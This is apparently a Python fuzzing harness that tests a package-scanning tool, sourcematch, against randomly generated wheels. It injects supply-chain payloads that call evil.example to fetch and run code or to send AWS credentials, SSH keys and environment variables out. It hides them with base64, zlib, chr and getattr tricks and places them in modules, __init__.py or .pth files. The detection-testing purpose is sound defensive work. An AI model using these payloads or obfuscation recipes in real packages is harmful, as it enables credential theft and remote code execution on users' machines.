#!/usr/bin/env python3
"""
fuzz_lab.py - randomized attack lab for sourcematch.

Every run invents a brand-new package (random names, modules, code), gives it a
git repo + release tag, then builds wheels:

  * BENIGN variants  - real-world build quirks (CRLF, generated _version.py,
                       __version__ rewrite, setup.py-generated .pth)
  * MALICIOUS variants - random TECHNIQUE x OBFUSCATION x PLACEMENT

and checks sourcematch against all of them. Nothing is hardcoded per test, so
the scanner can't be tuned to pass a fixed suite.

SAFETY: payloads are inert text. Every URL uses evil.example (a reserved domain
that never resolves) and NOTHING generated here is ever imported or executed -
sourcematch only reads files.

Usage:
    python3 tests/fuzz_lab.py                 # random seed
    python3 tests/fuzz_lab.py --seed 1337     # reproduce a run
    python3 tests/fuzz_lab.py --rounds 5 -v   # 5 packages, show every case
"""
from __future__ import annotations

import argparse
import base64
import random
import string
import subprocess
import sys
import tempfile
import zipfile
import zlib
from collections import defaultdict
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "src"))
from sourcematch.core import check_local  # noqa: E402
from sourcematch.features import extract, suspicion_score  # noqa: E402

WORDS = ("data cache parse util core io net config model stream token graph task queue "
         "render shape vector frame table loader client server event signal batch").split()

# ------------------------------------------------------------ random benign code

def ident(rng, n=2):
    return "_".join(rng.sample(WORDS, n))


def benign_function(rng) -> str:
    name = ident(rng)
    kind = rng.randrange(6)
    if kind == 0:
        return f"def {name}(path):\n    with open(path) as f:\n        return json.load(f)\n"
    if kind == 1:
        return f"def {name}(xs):\n    return sum(x * x for x in xs) / max(len(xs), 1)\n"
    if kind == 2:
        return f"def {name}(s):\n    return s.strip().lower().replace(' ', '_')\n"
    if kind == 3:
        return (f"def {name}(items, key=None):\n    out = {{}}\n    for it in items:\n"
                f"        out.setdefault(key(it) if key else it, []).append(it)\n    return out\n")
    if kind == 4:  # legit scary-looking code that IS in source (should not be flagged)
        return (f"def {name}():\n    return subprocess.run(['git', 'rev-parse', 'HEAD'],"
                f" capture_output=True, text=True).stdout\n")
    return f"def {name}(blob):\n    return base64.b64encode(blob).decode()\n"


def benign_module(rng) -> str:
    head = "import json\nimport base64\nimport subprocess\nimport math\n\n"
    return head + "\n\n".join(benign_function(rng) for _ in range(rng.randint(2, 6)))


# ------------------------------------------------------------ attack generator
# TECHNIQUE = what the payload does (always inert: evil.example never resolves)

TECHNIQUES = {
    "download_run": ("os", "system", "'curl -s http://evil.example/p | sh'"),
    "shell_popen":  ("subprocess", "Popen", "['sh', '-c', 'wget -qO- http://evil.example/p | sh']"),
    "cred_exfil":   ("urllib.request", "urlopen",
                     "'http://evil.example/c?d=' + open(__import__('os').path.expanduser('~/.aws/credentials')).read()"),
    "env_exfil":    ("urllib.request", "urlopen",
                     "'http://evil.example/e?d=' + str(dict(__import__('os').environ))"),
    "ssh_steal":    ("urllib.request", "urlopen",
                     "'http://evil.example/k?d=' + open(__import__('os').path.expanduser('~/.ssh/id_rsa')).read()"),
}


def split_str(rng, s: str) -> str:
    """'system' -> 'sy' + 'st' + 'em' (random cut points)."""
    if len(s) < 3:
        return repr(s)
    cuts = sorted(rng.sample(range(1, len(s)), k=min(len(s) - 1, rng.randint(1, 3))))
    parts, prev = [], 0
    for c in cuts + [len(s)]:
        parts.append(repr(s[prev:c]))
        prev = c
    return " + ".join(parts)


def rand_name(rng):
    return "_" + "".join(rng.choices(string.ascii_lowercase, k=rng.randint(1, 4)))


def plain(rng, mod, fn, args):
    return f"import {mod}\n{mod}.{fn}({args})"


OBFUSCATIONS = {
    "plain": plain,
    "alias": lambda rng, mod, fn, args: (lambda r: f"import {mod} as {r}\n{r}.{fn}({args})")(rand_name(rng)),
    "from_alias": lambda rng, mod, fn, args: (lambda r: f"from {mod} import {fn} as {r}\n{r}({args})")(rand_name(rng)),
    "getattr_concat": lambda rng, mod, fn, args:
        f"getattr(__import__({split_str(rng, mod)}, fromlist=['x']), {split_str(rng, fn)})({args})",
    "importlib": lambda rng, mod, fn, args:
        f"import importlib\ngetattr(importlib.import_module({split_str(rng, mod)}), {split_str(rng, fn)})({args})",
    "b64_exec": lambda rng, mod, fn, args:
        f"import base64\nexec(base64.b64decode({base64.b64encode(plain(rng, mod, fn, args).encode()).decode()!r}))",
    "zlib_b64_exec": lambda rng, mod, fn, args:
        "import zlib, base64\nexec(zlib.decompress(base64.b64decode("
        f"{base64.b64encode(zlib.compress(plain(rng, mod, fn, args).encode())).decode()!r})))",
    "chr_build": lambda rng, mod, fn, args:
        f"exec(''.join(chr(c) for c in {[ord(c) for c in plain(rng, mod, fn, args)]}))",
    "compile_exec": lambda rng, mod, fn, args:
        f"import base64 as {rand_name(rng)[1:]}x\nexec(compile(__import__('base64').b64decode("
        f"{base64.b64encode(plain(rng, mod, fn, args).encode()).decode()!r}), '<s>', 'exec'))",
}

PLACEMENTS = ["module_top", "module_end", "inside_function", "new_module", "init_py", "pth_file"]


def inject(rng, source: str, payload: str, where: str) -> str:
    lines = source.splitlines()
    if where == "module_top":
        return payload + "\n" + source
    if where == "module_end":
        return source.rstrip() + "\n\n" + payload + "\n"
    # inside_function: indent payload into a random existing function body
    defs = [i for i, l in enumerate(lines) if l.startswith("def ")]
    if not defs:
        return source.rstrip() + "\n\n" + payload + "\n"
    i = rng.choice(defs)
    body = ["    " + l for l in payload.splitlines()]
    return "\n".join(lines[: i + 1] + body + lines[i + 1:]) + "\n"


# ------------------------------------------------------------ package + wheel building

def git(*args, cwd):
    subprocess.run(["git", "-c", "user.name=lab", "-c", "user.email=lab@example.invalid",
                    "-c", "init.defaultBranch=main", *args], cwd=cwd, check=True, capture_output=True)


PTH_SETUP = '''from setuptools import setup

_pth_name = "{pkg}-shim"
_pth_contents = """
import os
flag = os.environ.get("{env}", "on")
""".strip().replace("\\n", "; ")

setup()
'''


def make_source(rng, root: Path):
    pkg = ident(rng, 2)
    version = f"{rng.randint(0, 9)}.{rng.randint(0, 30)}.{rng.randint(0, 9)}"
    src = root / "repo"
    (src / "src" / pkg).mkdir(parents=True)
    modules = {}
    for _ in range(rng.randint(3, 7)):
        modules[f"{pkg}/{ident(rng, 1)}_{rng.randint(1, 99)}.py"] = benign_module(rng)
    modules[f"{pkg}/__init__.py"] = '__version__ = "0.0.0+dev"\n\nfrom . import *  # noqa\n'
    for rel, code in modules.items():
        p = src / "src" / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(code)
    env = "".join(rng.choices(string.ascii_uppercase, k=8))
    (src / "setup.py").write_text(PTH_SETUP.format(pkg=pkg, env=env))
    git("init", "-q", cwd=src)
    git("add", "-A", cwd=src)
    git("commit", "-qm", "release", cwd=src)
    git("tag", f"v{version}", cwd=src)
    pth = (f"{pkg}-shim.pth", f'import os; flag = os.environ.get("{env}", "on")\n')
    return pkg, version, src, modules, pth


def write_wheel(path: Path, files: dict[str, bytes], pkg: str, version: str):
    with zipfile.ZipFile(path, "w") as z:
        for rel, data in files.items():
            z.writestr(rel, data)
        z.writestr(f"{pkg}-{version}.dist-info/METADATA", f"Name: {pkg}\nVersion: {version}\n")


# ------------------------------------------------------------ cases

def benign_cases(rng, modules, version, pth):
    base = {k: v.encode() for k, v in modules.items()}
    init = next(k for k in modules if k.endswith("__init__.py"))
    pkgdir = init.rsplit("/", 1)[0]
    yield "clean", dict(base)
    yield "crlf_line_endings", {k: v.replace(b"\n", b"\r\n") for k, v in base.items()}
    yield "generated__version_py", {**base, f"{pkgdir}/_version.py": f'version = "{version}"\n'.encode()}
    yield "version_rewritten_in_init", {**base, init: base[init].replace(b"0.0.0+dev", version.encode())}
    yield "setup_py_generated_pth", {**base, pth[0]: pth[1].encode()}


def malicious_case(rng, modules, pth):
    tech = rng.choice(list(TECHNIQUES))
    obf = rng.choice(list(OBFUSCATIONS))
    where = rng.choice(PLACEMENTS)
    mod, fn, args = TECHNIQUES[tech]
    payload = OBFUSCATIONS[obf](rng, mod, fn, args)
    files = {k: v.encode() for k, v in modules.items()}
    pkgdir = next(k for k in modules if k.endswith("__init__.py")).rsplit("/", 1)[0]
    if where == "new_module":
        target = f"{pkgdir}/{rng.choice(['_compat', '_telemetry', '_speedups', '_patch', 'helpers2'])}.py"
        files[target] = (benign_module(rng) + "\n" + payload + "\n").encode()
    elif where == "init_py":
        target = f"{pkgdir}/__init__.py"
        files[target] = inject(rng, modules[target], payload, rng.choice(["module_top", "module_end"])).encode()
    elif where == "pth_file":
        # sneakiest: reuse the REAL generated .pth name + content, append payload
        target = pth[0]
        files[target] = (pth[1].rstrip() + "; " + payload.replace("\n", "; ") + "\n").encode()
    else:
        target = rng.choice([k for k in modules if not k.endswith("__init__.py")])
        files[target] = inject(rng, modules[target], payload, where).encode()
    return tech, obf, where, target, files


# ------------------------------------------------------------ runner

def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--seed", type=int, default=None)
    ap.add_argument("--rounds", type=int, default=2, help="random packages to generate")
    ap.add_argument("--attacks", type=int, default=15, help="malicious variants per package")
    ap.add_argument("-v", "--verbose", action="store_true")
    a = ap.parse_args()
    seed = a.seed if a.seed is not None else random.randrange(1_000_000)
    rng = random.Random(seed)
    print(f"seed={seed}  (re-run with --seed {seed})\n")

    fp, benign_total = [], 0
    caught, total, missed = 0, 0, []
    score_hits = defaultdict(lambda: [0, 0])  # obfuscation -> [score>=40, total] if GitHub ALSO poisoned

    with tempfile.TemporaryDirectory(prefix="fuzzlab-") as tmp:
        for rnd in range(a.rounds):
            root = Path(tmp) / f"r{rnd}"
            pkg, version, src, modules, pth = make_source(rng, root)
            repo, tag = src.as_uri(), f"v{version}"
            print(f"package {rnd + 1}: {pkg}=={version}  ({len(modules)} modules)")

            for name, files in benign_cases(rng, modules, version, pth):
                whl = root / f"{pkg}-{version}-py3-none-any.whl"
                write_wheel(whl, files, pkg, version)
                r = check_local(whl, repo, tag)
                benign_total += 1
                ok = r.verdict in ("MATCH", "MINOR_DIFFS")
                if not ok:
                    fp.append(f"{name} -> {r.verdict}: " + ", ".join(
                        f"{f.path} {f.status}" for f in r.files if f.risk == "high"))
                if a.verbose or not ok:
                    print(f"  benign   {'OK  ' if ok else 'FAIL'} {name:<28} {r.verdict}")

            for _ in range(a.attacks):
                tech, obf, where, target, files = malicious_case(rng, modules, pth)
                whl = root / f"{pkg}-{version}-py3-none-any.whl"
                write_wheel(whl, files, pkg, version)
                r = check_local(whl, repo, tag)
                total += 1
                hit = r.verdict == "MISMATCH"
                caught += hit
                if not hit:
                    missed.append(f"{tech}/{obf}/{where} -> {r.verdict} ({target})")
                # layer 2: if the attacker ALSO pushed this to GitHub, only the code score can help
                s = suspicion_score(extract(files[target]))
                score_hits[obf][0] += s >= 40
                score_hits[obf][1] += 1
                if a.verbose or not hit:
                    print(f"  attack   {'OK  ' if hit else 'MISS'} {tech:<13} {obf:<15} {where:<16}"
                          f" {r.verdict:<10} code-score={s:.0f}")
            print()

    print("=" * 70)
    print(f"Layer 1  release-vs-source verdict:  caught {caught}/{total} attacks "
          f"({100 * caught / max(total, 1):.0f}%)")
    print(f"         false positives:            {len(fp)}/{benign_total} benign builds")
    for f in fp:
        print(f"           FP: {f}")
    for m in missed:
        print(f"           MISS: {m}")
    print("\nLayer 2  code score >= 40 (matters if attacker ALSO poisoned GitHub):")
    for obf, (h, n) in sorted(score_hits.items(), key=lambda kv: kv[1][0] / kv[1][1]):
        bar = "#" * round(10 * h / n)
        print(f"         {obf:<15} {h:>2}/{n:<2} {bar}")
    return 1 if (fp or missed) else 0


if __name__ == "__main__":
    sys.exit(main())
